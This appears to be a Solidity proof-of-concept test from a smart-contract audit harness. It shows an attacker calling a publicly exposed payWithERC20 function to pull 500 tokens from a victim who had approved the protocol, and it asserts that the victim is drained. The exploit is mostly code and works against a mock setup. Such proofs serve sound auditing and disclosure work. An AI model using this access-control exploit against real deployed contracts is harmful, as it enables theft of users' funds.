// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal admin setup: enable token as payment address
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim holds tokens and approves the protocol (normal use)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker directly calls the publicly exposed payWithERC20
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 500e18, "attacker did not steal tokens");
        assertLt(mockToken.balanceOf(victim), victimBefore, "victim not drained");
    }
}
